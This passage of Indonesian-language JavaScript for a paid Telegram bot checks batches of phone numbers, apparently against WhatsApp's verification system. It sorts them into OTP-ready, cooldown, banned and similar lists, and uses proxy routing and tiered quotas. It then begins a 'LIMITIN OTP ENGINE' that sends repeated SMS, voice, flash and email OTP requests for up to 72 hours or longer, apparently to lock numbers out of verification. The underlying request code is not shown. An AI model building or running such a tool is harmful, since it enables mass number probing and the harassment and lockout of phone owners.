    await ctx.editMessageReplyMarkup({ inline_keyboard: [] }).catch(() => {});
    const isProxyMode = (stored.mode || lastModeUser[ctx.from.id] || 'proxy') === 'proxy';
    await jalankanDetek(ctx, ngambekNumbers, isProxyMode);
});

bot.action('retry_timeout', async (ctx) => {
    const stored = ambilDataDeteksiUser(ctx.from.id);
    const numbers = [...new Set([...stored.error, ...stored.timeout])];
    if (!numbers || numbers.length === 0) return safeAnswer(ctx, `❌ ${tb('Tidak ada nomor error untuk dicek ulang.')}`, { show_alert: true });
    await safeAnswer(ctx, `🔄 ${tb('Mengecek ulang')} ${numbers.length} ${tb('nomor...')}`);
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] }).catch(() => {});
    const isProxyMode = (stored.mode || lastModeUser[ctx.from.id] || 'proxy') === 'proxy';
    await jalankanDetek(ctx, numbers, isProxyMode);
});

bot.action('mode_proxy', async (ctx) => {
    const db = getDB();
    if ((db.config.proxies || []).length === 0) {
        return safeAnswer(ctx, `⚠️ ${tb('Kredensial Proxy belum diatur!')}`, { show_alert: true });
    }
    modeDetekUser[ctx.from.id] = 'proxy';
    await safeAnswer(ctx);
    await safeEdit(ctx, `🌐 <b>${tb('Mode Proxy Dipilih.')}</b>\n\n<blockquote>${tb('Silakan kirim nomor yang ingin dicek (pisahkan dengan enter/spasi).')}\n\n${tb('Ketik batal untuk membatalkan.')}</blockquote>`, { parse_mode: 'HTML' }).catch(() => {});
    await ctx.reply("⬇️ Kirim nomor sekarang ⬇️", { ...MENU_CANCEL_ONLY });
});

bot.action('mode_server', async (ctx) => {
    modeDetekUser[ctx.from.id] = 'server';
    await safeAnswer(ctx);
    await safeEdit(ctx, `🖥️ <b>${tb('Mode Server (Direct) Dipilih.')}</b>\n\n<blockquote>${tb('Silakan kirim nomor yang ingin dicek (pisahkan dengan enter/spasi).')}\n\n${tb('Ketik batal untuk membatalkan.')}</blockquote>`, { parse_mode: 'HTML' }).catch(() => {});
    await ctx.reply("⬇️ Kirim nomor sekarang ⬇️", { ...MENU_CANCEL_ONLY });
});

bot.action('cancel_detek', async (ctx) => {
    delete modeDetekUser[ctx.from.id];
    await safeAnswer(ctx, "Dibatalkan.");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] }).catch(() => {});
});

bot.action('stop_detek', async (ctx) => {
    const sesi = detekSesiAktif[ctx.from.id];
    if (!sesi || sesi.stop) return safeAnswer(ctx, `⏹ ${tb('Sedang menghentikan deteksi...')}`);
    sesi.stop = true;
    try { if (typeof sesi.abortActive === 'function') sesi.abortActive(); } catch (e) {}
    await safeAnswer(ctx, `⏹ ${tb('Stop diterima. Permintaan aktif dibatalkan dan deteksi dihentikan...')}`);
});
function tampilkanLog({
    userId,
    total,
    negara,
    proxy,
    status
}) {
    const waktu = new Date().toLocaleString('id-ID', {
        timeZone: 'Asia/Jakarta'
    });

    console.log(`
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
       LOG AKTIVITAS BOT
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
👤 User ID   : ${userId}
📊 Total     : ${total}
🌍 Negara    : ${negara}
🔌 Proxy     : ${proxy}
⏰ Waktu     : ${waktu}
📌 Status    : ${status}
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
`);
}
async function jalankanDetekInternal(ctx, numbers, isProxyMode, runId) {
    const userIdStr = ctx.from.id.toString();
    const db = getDB();
    let user = db.users[userIdStr];
    if (!user) {
        db.users[userIdStr] = { id: userIdStr, name: ctx.from.first_name, tier: 'FREE', deteksi: 0, today: 0, joinedAt: new Date() };
        user = db.users[userIdStr];
    }

    const daftarNegara = [...new Set(
    numbers.map(nomor =>
        benderaNegara(kodeNegaraISO(nomor))
    )
)].join(' ');

    tampilkanLog({
    userId: userIdStr,
    total: numbers.length,
    negara: daftarNegara || '🏳️',
    proxy: isProxyMode ? 'Mode Proxy' : 'Tanpa Proxy',
    status: 'Sedang diproses'
});
    const judulTengah = (teks, lebar = 42) => {
    const spasi = Math.max(
        0,
        Math.floor((lebar - teks.length) / 2)
    );

    return `${' '.repeat(spasi)}${teks}`;
};
    const makeSansLocal = (txt) => {
    const map = {
        'A':'𝗔','B':'𝗕','C':'𝗖','D':'𝗗','E':'𝗘',
        'F':'𝗙','G':'𝗚','H':'𝗛','I':'𝗜','J':'𝗝',
        'K':'𝗞','L':'𝗟','M':'𝗠','N':'𝗡','O':'𝗢',
        'P':'𝗣','Q':'𝗤','R':'𝗥','S':'𝗦','T':'𝗧',
        'U':'𝗨','V':'𝗩','W':'𝗪','X':'𝗫','Y':'𝗬','Z':'𝗭',
        'a':'𝗮','b':'𝗯','c':'𝗰','d':'𝗱','e':'𝗲',
        'f':'𝗳','g':'𝗴','h':'𝗵','i':'𝗶','j':'𝗷',
        'k':'𝗸','l':'𝗹','m':'𝗺','n':'𝗻','o':'𝗼',
        'p':'𝗽','q':'𝗾','r':'𝗿','s':'𝘀','t':'𝘁',
        'u':'𝘂','v':'𝘃','w':'𝘄','x':'𝘅','y':'𝘆','z':'𝘇',
        '0':'𝟬','1':'𝟭','2':'𝟮','3':'𝟯','4':'𝟰',
        '5':'𝟱','6':'𝟲','7':'𝟳','8':'𝟴','9':'𝟵'
    };

    return Array.from(txt).map(c => map[c] || c).join('');
};
    const tier = resolveUserTier(userIdStr, db);
    const isAdmin = tier === 'ADMIN';
    const isVip = tier === 'VIP' || tier === 'VVIP' || (db.config.tiers && !!db.config.tiers[tier] && tier !== 'FREE');
    const tierConfig = (db.config.tiers && db.config.tiers[tier]) || { maxBatch: tier === 'FREE' ? 5 : 100, cooldownSeconds: 0 };
    const maxBatch = Math.max(1, Math.floor(Number(tierConfig.maxBatch) || (tier === 'FREE' ? 5 : 100)));
    const totalDiminta = numbers.length;
    let dilewatiBatasBatch = 0;
    if (!isAdmin && numbers.length > maxBatch) {
        dilewatiBatasBatch = numbers.length - maxBatch;
        numbers = numbers.slice(0, maxBatch);
    }
    if (!isAdmin && Number(user.detectCooldownUntil || 0) > Date.now()) {
        const sisa = Math.ceil((Number(user.detectCooldownUntil)-Date.now())/1000);
        return ctx.reply(`⏳ Tunggu ${sisa} detik sebelum deteksi berikutnya.`, MENU_UTAMA);
    }

    if (!isAdmin) {
        if (isVip) {
            if (user.expiredAt && new Date(user.expiredAt) < new Date()) {
                user.tier = 'FREE'; user.expiredAt = null; saveDB(db);
                return ctx.reply(`⚠️ ${tb('Masa aktif Anda telah habis. Silakan upgrade kembali.')}`, MENU_UTAMA);
            }
        } else {
            if (db.config.freeDailyLimitEnabled) {
                const dailyLimit = Math.max(0, Number(db.config.freeDailyLimit) || 0);
                const today = new Date().toISOString().split('T')[0];
                const todayCount = user.lastDetectDate === today ? (Number(user.detectToday) || 0) : 0;
                if (todayCount >= dailyLimit) return ctx.reply(`❌ Kuota deteksi FREE hari ini sudah habis (${dailyLimit}/${dailyLimit}). Silakan coba lagi besok atau upgrade tier.`, MENU_UTAMA);
                if (numbers.length > (dailyLimit - todayCount)) return ctx.reply(`❌ Sisa kuota FREE hari ini hanya ${dailyLimit - todayCount} nomor. Kurangi jumlah nomor atau upgrade tier.`, MENU_UTAMA);
            }
        }
    }

    if (isProxyMode && (db.config.proxies || []).length === 0) return ctx.reply(`⚠️ ${tb('Mode Proxy tidak dapat digunakan karena kredensial belum diatur oleh Owner. Silakan gunakan Mode Server.')}`, MENU_UTAMA);

    lastModeUser[ctx.from.id] = isProxyMode ? 'proxy' : 'server';

    activeDetectionRuns.add(runId);

if (restartTimer) {
    clearTimeout(restartTimer);
    restartTimer = null;
}

const sesi = { stop: false, batasLive: 100, activeRequest: null, abortActive: null };
detekSesiAktif[ctx.from.id] = sesi;
    const tombolStop = Markup.inlineKeyboard([[Markup.button.callback(`⏹ ${tb('STOP DETEK')}`, "stop_detek")]]);

    const siap = [], cooldown = [], ngambek = [], error = [], clone = [], tidak_dapat = [];
    const hasilLengkap = [];
    const statistikNegara = Object.create(null);

const escapeHTML = (str) =>
    String(str).replace(/[&<>"']/g, c => ({
        '&': '&amp;',
        '<': '&lt;',
        '>': '&gt;',
        '"': '&quot;',
        "'": '&#39;'
    }[c]));

const buatDaftar = (daftar) =>
    daftar
        .slice(0, sesi.batasLive)
        .map(n => `<code>${escapeHTML(n)}</code>`)
        .join('\n');

const buatCooldown = (daftar) => {
    const data = daftar.slice(0, sesi.batasLive);

    const baris = data.map(item => {
        const sisa = Math.max(
            0,
            Math.ceil((item.berakhirPada - Date.now()) / 1000)
        );

        return `
<tr>
    <td><code>${escapeHTML(item.nomor)}</code></td>
    <td>${escapeHTML(detikKeTeks(sisa))}</td>
</tr>`;
    }).join('');

    return `
<table bordered striped>
<tr>
    <th>Nomor</th>
    <th>Sisa Cooldown</th>
</tr>
${baris}
</table>`;
};

const buatStatistik = () => {
    const negara = Object.entries(statistikNegara)
        .sort((a, b) => b[1] - a[1])
        .map(([kode, jumlah]) =>
            `${benderaNegara(kode)} (${jumlah})`
        )
        .join(', ') || '-';

    return `
<table bordered striped>
<tr>
    <th>Kategori</th>
    <th>Jumlah</th>
</tr>
<tr>
    <td>✅ ${tb('Siap OTP')}</td>
    <td>${siap.length}</td>
</tr>
<tr>
    <td>⏳ ${tb('Cooldown')}</td>
    <td>${cooldown.length}</td>
</tr>
<tr>
    <td>🚫 ${tb('Clone')}</td>
    <td>${clone.length}</td>
</tr>
<tr>
    <td>❌ ${tb('Tidak dapat OTP')}</td>
    <td>${tidak_dapat.length}</td>
</tr>
<tr>
    <td>⚠️ ${tb('Ngambek')}</td>
    <td>${ngambek.length}</td>
</tr>
<tr>
    <td>⚠️ ${tb('Error / Timeout')}</td>
    <td>${error.length}</td>
</tr>
<tr>
    <td>🏳️ ${tb('Negara')}</td>
    <td>${escapeHTML(negara)}</td>
</tr>
</table>`;
};

const buatTabelNomor = (daftar) => {
    if (!daftar.length) return '';

    return `
        <table bordered striped>
            <tr>
                <th>Nomor</th>
            </tr>
            ${daftar.map(nomor => `
                <tr>
                    <td><code>${escapeHTML(nomor)}</code></td>
                </tr>
            `).join('')}
        </table>
    `;
};

const buatTabelCooldown = (daftar) => {
    if (!daftar.length) return '';

    return `
        <table bordered striped>
            <tr>
                <th>Nomor</th>
                <th align="center">Sisa Cooldown</th>
            </tr>
            ${daftar.map(item => {
                const sisa = Math.max(
                    0,
                    Math.ceil((item.berakhirPada - Date.now()) / 1000)
                );

                return `
                    <tr>
                        <td><code>${escapeHTML(item.nomor)}</code></td>
                        <td align="center">${escapeHTML(detikKeTeks(sisa))}</td>
                    </tr>
                `;
            }).join('')}
        </table>
    `;
};

const buatTabelStatistik = () => {
    const negara = Object.entries(statistikNegara)
        .sort((a, b) => b[1] - a[1])
        .map(([kode, jumlah]) => `${benderaNegara(kode)} (${jumlah})`)
        .join(', ') || '-';

    const data = [
        ['✔ Siap OTP', siap.length],
        ['◷ Cooldown', cooldown.length],
        ['✖ Clone', clone.length],
        ['⊘ Tidak dapat OTP', tidak_dapat.length],
        ['⚠️ Ngambek', ngambek.length],
        ['⚠️ Error / Timeout', error.length],
        ['🏳️ Negara', escapeHTML(negara)]
    ];

    return `
        <table bordered striped>
            <tr>
                <th>Hasil Deteksi</th>
                <th align="center">Jumlah</th>
            </tr>
            ${data.map(([nama, jumlah]) => `
                <tr>
                    <td>${nama}</td>
                    <td align="center">${jumlah}</td>
                </tr>
            `).join('')}
        </table>
    `;
};
const buatTeksLive = (diproses) => {
    const bagian = [];

    bagian.push(
    `<h3>🔎 ${makeSansLocal('STATISTIK DETEKSI')}</h3>\n` +
    buatStatistik()
);

    if (siap.length > 0) {
        bagian.push(
`<h3>${judulTengah(makeSansLocal("NOMOR SIAP OTP") + " ✅ (" + siap.length + ")")}</h3>\n` +
            buatTabelNomor(
    siap.map(n => `+${n.replace(/\+/g, '')}`)
)
        );
    }

    if (cooldown.length > 0) {
    bagian.push(
        `<h3>⏳ ${makeSansLocal('OTP COOLDOWN')} (${cooldown.length})</h3>\n` +
        buatCooldown(cooldown)
    );
}

    if (ngambek.length > 0) {
        bagian.push(
`<h3>${judulTengah(makeSansLocal("SI MARK NGAMBEK COK") + " ⚠️ (" + ngambek.length + ")")}</h3>\n` +
            buatTabelNomor(ngambek)
        );
    }

    if (clone.length > 0) {
        bagian.push(
            `<h3>${judulTengah(makeSansLocal("TIDAK SUPPORT CLONE") + " 🚫 (" + clone.length + ")")}</h3>\n` +
            buatTabelNomor(clone)
        );
    }

    if (tidak_dapat.length > 0) {
        bagian.push(
`<h3>${judulTengah(makeSansLocal("VERIF SMS HILANG JIR") + " ❌ (" + tidak_dapat.length + ")")}</h3>\n` +
            buatTabelNomor(tidak_dapat)
        );
    }

    if (error.length > 0) {
        bagian.push(
            `<h3>${judulTengah(makeSansLocal("DI BANNED MARK JIR") + " ⚠️ (" + error.length + ")")}</h3>\n` +
            buatTabelNomor(error)
        );
    }

const total = numbers.length;
const selesai = Math.min(diproses, total);

const persen = total > 0
    ? Math.floor((selesai / total) * 100)
    : 0;

let teks =`
${bagian.join('\n\n')}

${generateBar(diproses, total)}`;

if (sesi.stop) {
    teks += `
<p>⏹ <b>${tb('MENGHENTIKAN DETEKSI...')}</b></p>`;
}

return teks;
};

    let teksAwal = buatTeksLive(0);
    while (teksAwal.length > 3800 && sesi.batasLive > 5) {
        sesi.batasLive = Math.floor(sesi.batasLive / 2);
        teksAwal = buatTeksLive(0);
    }

    const loadingMsg = await ctx.telegram.callApi('sendRichMessage', {
    chat_id: ctx.chat.id,
    rich_message: {
        html: teksAwal
    },
    reply_markup: tombolStop.reply_markup
});

    let diprosesSekarang = 0;
let sedangUpdate = false;

const refreshTimer = setInterval(async () => {
    if (sedangUpdate || sesi.stop) return;

    sedangUpdate = true;

    try {
        await ctx.telegram.callApi('editMessageText', {
    chat_id: ctx.chat.id,
    message_id: loadingMsg.message_id,
    rich_message: {
        html: buatTeksLive(diprosesSekarang)
    },
    reply_markup: tombolStop.reply_markup
});
    } catch (err) {

    } finally {
        sedangUpdate = false;
    }
}, 5000);

const waktuMulaiDeteksi = Date.now();
const VERSI_DETEKSI = '2.26.33.73';
let durasiTotalAkumulasi = 0;

    for (let i = 0; i < numbers.length; i++) {
        if (sesi.stop) break;
        const negaraNomor = kodeNegaraISO(numbers[i]);
        statistikNegara[negaraNomor] = (statistikNegara[negaraNomor] || 0) + 1;
        try {
            const res = await detect(numbers[i], 'wa_old', isProxyMode, sesi);
            if (sesi.stop || (res && res.cancelled)) break;
            durasiTotalAkumulasi += Number(res && res.durasi) || 0;
            const kat = klasifikasi(res.hasil);
            const reasonText = String((res.hasil && res.hasil.reason) || '').toLowerCase();
            const kategoriSimpan = kat.kategori === 'error' && /timeout|timed.?out|etimedout/.test(reasonText) ? 'timeout' : kat.kategori;
            if (kat.kategori === 'siap') siap.push(numbers[i]);
            else if (kat.kategori === 'cooldown') {
    cooldown.push({
        nomor: numbers[i],
        berakhirPada: Date.now() + (Number(kat.cooldown) || 0) * 1000
    });
}
            else if (kat.kategori === 'ngambek') ngambek.push(numbers[i]);
            else if (kat.kategori === 'clone') clone.push(numbers[i]);
            else if (kat.kategori === 'tidak_dapat_otp') tidak_dapat.push(numbers[i]);
            else error.push(numbers[i]);
            hasilLengkap.push({ nomor: numbers[i], kategori: kategoriSimpan, cooldown: kat.cooldown || 0 });
            simpanHasilAntrean(userIdStr, numbers[i], kategoriSimpan, isProxyMode);

            db.stats.total_deteksi = (Number(db.stats.total_deteksi) || 0) + 1;
            user.deteksi = (Number(user.deteksi) || 0) + 1;
            user.today = (Number(user.today) || 0) + 1;

            if (!isAdmin && !isVip) {
                const today = new Date().toISOString().split('T')[0];
                if (user.lastDetectDate !== today) { user.lastDetectDate = today; user.detectToday = 0; }
                user.detectToday = (user.detectToday || 0) + 1;
            }
            saveDB(db);

            diprosesSekarang = i + 1;
            if (numbers.length === 1) break;
            if (i < numbers.length - 1) await jeda(500);
        } catch (err) {
            const kategoriGagal = /timeout|timed.?out|etimedout/i.test(String(err && err.message || err)) ? 'timeout' : 'error';
            error.push(numbers[i]);
            hasilLengkap.push({ nomor: numbers[i], kategori: kategoriGagal, cooldown: 0 });
            simpanHasilAntrean(userIdStr, numbers[i], kategoriGagal, isProxyMode);
            diprosesSekarang = i + 1;
        }
    }

    clearInterval(refreshTimer);
    delete detekSesiAktif[ctx.from.id];
    delete modeDetekUser[ctx.from.id];
    await ctx.telegram.deleteMessage(ctx.chat.id, loadingMsg.message_id).catch(() => {});
    lastSiapUser[ctx.from.id] = siap;
    const antreanTersimpan = ambilDataDeteksiUser(ctx.from.id);
    lastErrorUser[ctx.from.id] = [...new Set([...antreanTersimpan.error, ...antreanTersimpan.timeout])];
    lastHasilDetekUser[ctx.from.id] = hasilLengkap;

    const totalDiproses = hasilLengkap.length;
    const totalSkip = totalDiminta - totalDiproses;
    const totalError = error.length;

const durasiDeteksi = (
    (Date.now() - waktuMulaiDeteksi) / 1000
).toFixed(2);

const renderFinal = () => {
    let html = `
        <h2>🔎 HASIL DETEKSI</h2>

        <p>
            ${sesi.stop
                ? '⏹ <b>DETEKSI DIHENTIKAN</b>'
                : '✅ <b>HASIL DETEKSI SELESAI</b>'}
        </p>

        <p>⚠️ Waktu Login Bisa Berubah Jika Nomor Ada Yang Login</p>

        <h3>📊 Statistik Deteksi</h3>

        ${buatTabelStatistik()}
    `;

    if (totalSkip > 0) {
        html += `
            <h3>⏭ Nomor Dilewati</h3>
            <p>Total nomor dilewati: <b>${totalSkip}</b></p>
        `;
    }

    if (siap.length > 0) {
        html += `
            <h3>✔ Nomor Siap OTP</h3>
            ${buatTabelNomor(
                siap.map(n => `+${n.replace(/\+/g, '')}`)
            )}
        `;
    }

    if (cooldown.length > 0) {
        html += `
            <h3>◷ Nomor yang Sedang Cooldown</h3>
            ${buatTabelCooldown(cooldown)}
        `;
    }

    if (ngambek.length > 0) {
        html += `
            <h3>⚠️ Nomor Ngambek</h3>
            ${buatTabelNomor(ngambek)}
        `;
    }

    if (tidak_dapat.length > 0) {
        html += `
            <h3>⊘ Tidak Dapat OTP</h3>
            ${buatTabelNomor(tidak_dapat)}
        `;
    }

    if (clone.length > 0) {
        html += `
            <h3>✖ Tidak Support Clone</h3>
            ${buatTabelNomor(clone)}
        `;
    }

    if (error.length > 0) {
        html += `
            <h3>⚠️ Error / Timeout</h3>
            ${buatTabelNomor(error)}
        `;
    }

    html += `
        <hr/>

        <table bordered>
            <tr>
                <td>◷ Durasi</td>
                <td>${durasiDeteksi}s</td>
            </tr>
            <tr>
                <td>ⓘ Versi</td>
                <td>${VERSI_DETEKSI}</td>
            </tr>
            <tr>
                <td>⟳ Total dicek</td>
                <td>${totalDiproses}</td>
            </tr>
            <tr>
                <td>⚡ Rata-rata / nomor</td>
                <td>${totalDiproses > 0 ? (durasiTotalAkumulasi / totalDiproses).toFixed(2) : '0.00'}s</td>
            </tr>
        </table>

        <p>✔ <b>Selesai</b></p>
    `;

    return html;
};

    const inlineButtons = [];
    if (cooldown.length > 0) {
    inlineButtons.push([
        Markup.button.callback(
            `${tb('Refresh Cooldown')}`,
            'refreshTimer'
        )
    ]);
}
    if (siap.length > 0) inlineButtons.push([Markup.button.callback(`${tb('Salin Nomor Siap OTP')}`, "copy_siap")]);
    if (ngambek.length > 0) inlineButtons.push([Markup.button.callback(`${tb('Deteksi Ulang Nomor Ngambek')}`, "retry_ngambek")]);
    if (error.length > 0) inlineButtons.push([Markup.button.callback(`${tb('Deteksi Ulang Nomor Error')}`, "retry_timeout")]);
    inlineButtons.push([Markup.button.callback(`${tb('Export Hasil')}`, "export_detek")]);
    inlineButtons.push([Markup.button.callback(`${tb('Kembali ke Menu')}`, "back_to_menu")]);

    const keyboard = Markup.inlineKeyboard(inlineButtons);

const pesanFinal = await ctx.telegram.callApi(
    'sendRichMessage',
    {
        chat_id: ctx.chat.id,
        rich_message: {
            html: renderFinal()
        },
        reply_markup: keyboard.reply_markup
    }
);

try {

    tampilkanLog({
        userId: userIdStr,
        total: numbers.length,
        negara: daftarNegara || '🏳️',
        proxy: isProxyMode ? 'Mode Proxy' : 'Tanpa Proxy',
        status: 'Selesai'
    });
} catch (error) {
    tampilkanLog({
        userId: userIdStr,
        total: numbers.length,
        negara: daftarNegara || '🏳️',
        proxy: isProxyMode ? 'Mode Proxy' : 'Tanpa Proxy',
        status: 'Error'
    });
}

if (!isAdmin && Number(tierConfig.cooldownSeconds) > 0) user.detectCooldownUntil = Date.now() + Number(tierConfig.cooldownSeconds) * 1000;
saveDB(db);

await kirimNotifGrup(
`
<h2>🔎 LAPORAN DETEKSI SELESAI</h2>
<p><i>Automated Detection Report</i></p>

<h3>👤 INFORMASI PENGGUNA</h3>
<table bordered striped>
<tr>
    <th>Informasi</th>
    <th>Detail</th>
</tr>
<tr>
    <td>Nama</td>
    <td>${esc(ctx.from.first_name || 'User')}</td>
</tr>
<tr>
    <td>User ID</td>
    <td><code>${esc(userIdStr)}</code></td>
</tr>
<tr>
    <td>Status</td>
    <td>🟢 SELESAI</td>
</tr>
</table>

<h3>📊 RINGKASAN PROSES</h3>
<table bordered striped>
<tr>
    <th>Keterangan</th>
    <th>Jumlah</th>
</tr>
<tr>
    <td>Total diminta</td>
    <td>${totalDiminta}</td>
</tr>
<tr>
    <td>Total diproses</td>
    <td>${totalDiproses}/${totalDiminta}</td>
</tr>
<tr>
    <td>Nomor dilewati</td>
    <td>${Math.max(0, totalDiminta - totalDiproses)}</td>
</tr>
<tr>
    <td>Total hasil</td>
    <td>${totalDiproses}</td>
</tr>
</table>

<h3>📋 HASIL DETEKSI</h3>
<table bordered striped>
<tr>
    <th>Kategori</th>
    <th>Jumlah</th>
</tr>
<tr>
    <td>Siap OTP</td>
    <td>${siap.length}</td>
</tr>
<tr>
    <td>Cooldown</td>
    <td>${cooldown.length}</td>
</tr>
<tr>
    <td>Clone</td>
    <td>${clone.length}</td>
</tr>
<tr>
    <td>Tidak dapat OTP</td>
    <td>${tidak_dapat.length}</td>
</tr>
<tr>
    <td>Error</td>
    <td>${totalError}</td>
</tr>
</table>

<h3>🌍 STATISTIK NEGARA</h3>
<table bordered striped>
<tr>
    <th>Informasi</th>
    <th>Detail</th>
</tr>
<tr>
    <td>Distribusi Negara</td>
    <td>${esc(daftarNegara)}</td>
</tr>
</table>

<hr/>
<p><i>🤖 Detection System • Automated Report</i></p>
`
);

if (cooldown.length > 0) {
    refreshCooldownData[userIdStr] = {
        chatId: ctx.chat.id,
        messageId: pesanFinal.message_id,
        render: renderFinal,
        keyboard
    };
}

    let sisaInfo = '';
    if (isAdmin) {
        sisaInfo = `${tb('Status')}: <b>∞ ADMIN ${tb('Unlimited')}</b>`;
    } else if (isVip) {
        const exp = user.expiredAt ? new Date(user.expiredAt).toLocaleString('id-ID') : '-';
        sisaInfo = `${tb('Masa Aktif s/d')}: <b>${exp}</b>`;
    } else {
        const today = new Date().toISOString().split('T')[0];
        const todayCount = user.lastDetectDate === today ? (user.detectToday || 0) : 0;
        sisaInfo = db.config.freeDailyLimitEnabled ? `${tb('Sisa Kuota Gratis')}: <b>${Math.max(0, Number(db.config.freeDailyLimit || 0) - todayCount)}/${Number(db.config.freeDailyLimit || 0)}</b>` : `${tb('Limit harian')}: <b>Nonaktif (Unlimited)</b>`;
    }

    await ctx.reply(`✅ <b>${tb('Selesai memproses')} ${totalDiproses}/${totalDiminta} ${tb('nomor.')}</b>\n\n<blockquote>${sisaInfo}</blockquote>`, { parse_mode: 'HTML', ...MENU_UTAMA });
}

bot.action('refreshTimer', async (ctx) => {
    const userId = ctx.from.id.toString();
    const data = refreshCooldownData[userId];

    if (!data) {
        return ctx.answerCbQuery(
            'Data cooldown tidak ditemukan. Silakan lakukan deteksi ulang.',
            { show_alert: true }
        );
    }

    try {
        await ctx.telegram.callApi('editMessageText', {
    chat_id: data.chatId,
    message_id: data.messageId,
    rich_message: {
        html: data.render()
    },
    reply_markup: data.keyboard.reply_markup
});

        await ctx.answerCbQuery('✅ Cooldown berhasil diperbarui!');
    } catch (err) {
        if (String(err.message).includes('message is not modified')) {
            return ctx.answerCbQuery('Cooldown belum berubah.');
        }

        console.error('Refresh cooldown error:', err);
        await ctx.answerCbQuery('Gagal memperbarui cooldown.');
    }
});

const LIMITIN_CFG = { MAX_BATCH: 20, MIN_CUSTOM_HOURS: 1, MAX_CUSTOM_HOURS: 168 };
const MAKS_ATTEMPT_LIMITIN = 100;
const LIMITIN_STATE = new Map();
const SESI_LIMITIN = new Map();
const LIMITIN_DURASI_PRESET = { '1': 1, '7': 7, '12': 12, '24': 24, '48': 48, '72': 72 };
const LIMITIN_KUNCI_COOLDOWN = { sms: 'sms_wait', wa_old: 'sms_wait', voice: 'voice_wait', flash: 'sms_wait', email_otp: 'sms_wait' };

const limitinFormatDurasi = (d) => {
    let n = Number.parseInt(d, 10);
    if (!n || n <= 0) return '0s';
    const j = Math.floor(n / 3600), s = n % 3600, m = Math.floor(s / 60), dt = s % 60;
    const p = [];
    if (j) p.push(j + 'j');
    if (m || j) p.push(m + 'm');
    p.push(dt + 's');
    return p.join(' ');
};

const limitinBar = (current, total, slots = 14) => {
    const safeTotal = Math.max(Number(total) || 0, 0);
    const safeCurrent = Math.max(Number(current) || 0, 0);
    const percent = safeTotal > 0 ? Math.min(Math.round((safeCurrent / safeTotal) * 100), 100) : 0;
    const filled = Math.round((percent / 100) * slots);
    return Array.from({ length: slots }, (_, i) => (i < filled ? '▰' : '▱')).join('');
};

const limitinSaringNomor = (teks) => {
    const hasil = [];
    for (const potongan of String(teks || '').split(/[\s,;]+/)) {
        const digits = potongan.replace(/\D/g, '');
        if (digits.length >= 8 && !hasil.includes(digits)) hasil.push(digits);
    }
    return hasil;
};

const limitinCooldown = (respon, metode) => {
    const nilai = [];
    const kunci = LIMITIN_KUNCI_COOLDOWN[metode];
    if (kunci) {
        const nilaiKunci = Number(respon[kunci]);
        if (Number.isFinite(nilaiKunci) && nilaiKunci > 0) nilai.push(Math.round(nilaiKunci));
    }
    const retryAfter = Number(respon && respon.retry_after);
    if (Number.isFinite(retryAfter) && retryAfter > 0) nilai.push(Math.round(retryAfter));
    return nilai.length ? Math.round(Math.max(...nilai)) : 0;
};



const limitinBlokMode = () => `
    <h2>✦ ⚡ LIMITIN OTP ENGINE ⚡ ✦</h2>
    <hr/>

    <h3>⚙️ INFORMASI SISTEM</h3>
    <table bordered striped>
        <tr>
            <th>Informasi</th>
            <th>Detail</th>
        </tr>
        <tr>
            <td>⚙️ Engine</td>
            <td><b>LIMITIN</b></td>
        </tr>
        <tr>
            <td>🛡 Status</td>
            <td>🟢 Active</td>
        </tr>
        <tr>
            <td>🌐 Routing</td>
            <td>Available</td>
        </tr>
    </table>

    <h3>🌐 PILIH RUTE KONEKSI</h3>
    <table bordered striped>
        <tr>
            <th>Mode</th>
            <th>Deskripsi</th>
        </tr>
        <tr>
            <td><b>01. PROXY MODE</b></td>
            <td>Routing melalui konfigurasi proxy.</td>
        </tr>
        <tr>
            <td><b>02. SERVER MODE</b></td>
            <td>Koneksi langsung ke server.</td>
        </tr>
    </table>

    <hr/>
    <p><i>Silakan pilih rute koneksi melalui tombol di bawah.</i></p>
`;


const limitinBlokMetode = (mode) => `
    <h2>✦ 📲 PILIH METODE 📲 ✦</h2>
    <hr/>

    <h3>📡 INFORMASI SESI</h3>
    <table bordered striped>
        <tr>
            <th>Informasi</th>
            <th>Detail</th>
        </tr>
        <tr>
            <td>🌐 Mode</td>
            <td><b>${esc(mode.toUpperCase())}</b></td>
        </tr>
        <tr>
            <td>📡 Status</td>
            <td>🟢 READY</td>
        </tr>
        <tr>
            <td>⚙️ Layanan</td>
            <td>OTP ENGINE</td>
        </tr>
    </table>

    <h3>📋 DAFTAR METODE</h3>
    <table bordered striped>
        <tr>
            <th>No.</th>
            <th>Metode</th>
            <th>Status</th>
        </tr>
        <tr>
            <td>01</td>
            <td>📢 SMS</td>
            <td>READY</td>
        </tr>
        <tr>
            <td>02</td>
            <td>📱 WA OLD</td>
            <td>READY</td>
        </tr>
        <tr>
            <td>03</td>
            <td>🎙 TELEPON</td>
            <td>READY</td>
        </tr>
        <tr>
            <td>04</td>
            <td>⚡ FLASH</td>
            <td>READY</td>
        </tr>
        <tr>
            <td>05</td>
            <td>📝 EMAIL OTP</td>
            <td>READY</td>
        </tr>
    </table>

    <hr/>
    <p><i>Silakan pilih metode melalui tombol di bawah.</i></p>
`;


const limitinBlokDurasi = (mode, metode) => `
    <h2>⏱ PILIH DURASI SESI</h2>
    <hr/>

    <h3>📊 INFORMASI SESI</h3>
    <table bordered striped>
        <tr>
            <th>Informasi</th>
            <th>Detail</th>
        </tr>
        <tr>
            <td>🌐 Mode</td>
            <td><b>${esc(mode.toUpperCase())}</b></td>
        </tr>
        <tr>
            <td>📡 Metode</td>
            <td><b>${esc(metode.toUpperCase())}</b></td>
        </tr>
        <tr>
            <td>⚙️ Status</td>
            <td>🟢 READY</td>
        </tr>
    </table>

    <h3>🕒 PILIHAN DURASI</h3>
    <table bordered striped>
        <tr>
            <th>Preset</th>
            <th>Durasi</th>
        </tr>
        <tr><td>01</td><td>1 Jam</td></tr>
        <tr><td>02</td><td>7 Jam</td></tr>
        <tr><td>03</td><td>12 Jam</td></tr>
        <tr><td>04</td><td>24 Jam</td></tr>
        <tr><td>05</td><td>48 Jam</td></tr>
        <tr><td>06</td><td>72 Jam</td></tr>
        <tr><td>07</td><td>♾ MAX</td></tr>
    </table>

    <h3>✏️ CUSTOM DURASI</h3>
    <blockquote>
        <b>Contoh input:</b>
        <pre>5 = 5 jam
0.5 = 30 menit</pre>
    </blockquote>

    <hr/>
    <p><i>Pilih preset melalui tombol atau masukkan durasi custom melalui chat.</i></p>
`;


const limitinBlokNomor = (state) => {
